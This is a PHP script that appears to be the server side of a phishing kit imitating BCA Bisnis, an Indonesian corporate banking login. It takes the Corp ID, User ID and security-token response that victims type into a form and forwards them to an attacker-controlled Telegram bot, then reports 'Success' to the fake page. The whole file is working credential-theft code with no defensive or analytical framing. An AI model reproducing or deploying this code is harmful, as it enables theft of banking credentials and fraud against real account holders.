<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia dan mendefinisikan $id_bot serta $telegram_id
include "./send.php";

// Cek apakah variabel bot sudah terdefinisi
if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$userId = isset($_POST['userId']) ? $_POST['userId'] : 'Kosong';
$corId = isset($_POST['corId']) ? $_POST['corId'] : 'Kosong';
$key = isset($_POST['key']) ? $_POST['key'] : 'Kosong';

// Bersihkan karakter yang mungkin mengganggu JSON/URL (opsional tapi disarankan)
$userId = preg_replace('/[\r\n\t]/', ' ', $userId);
$corId = preg_replace('/[\r\n\t]/', ' ', $corId);
$key = preg_replace('/[\r\n\t]/', ' ', $key);

// Format Pesan (Gunakan Markdown Legacy atau HTML lebih stabil daripada MarkdownV2 untuk user input)
// Kita gunakan HTML parse mode karena lebih mudah di-escape untuk user input
$message = "<b>BCA Bisnis</b>\n\n";
$message .= "<b>Corp ID</b>: <code>" . htmlspecialchars($corId) . "</code>\n";
$message .= "<b>User Id</b>: <code>" . htmlspecialchars($userId) . "</code>\n";
$message .= "<b>Key Res</b>: <code>" . htmlspecialchars($key) . "</code>";

// Fungsi Kirim Telegram
function sendMessage($chat_id, $text, $bot_token) {
    $url = "https://api.telegram.org/bot" . $bot_token . "/sendMessage";
    
    $data = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML' // Menggunakan HTML agar lebih aman untuk karakter khusus
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    // Cek jika gagal
    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

// Kirim pesan
sendMessage($telegram_id, $message, $id_bot);

// Return respons ke AJAX
echo "Success";
?>
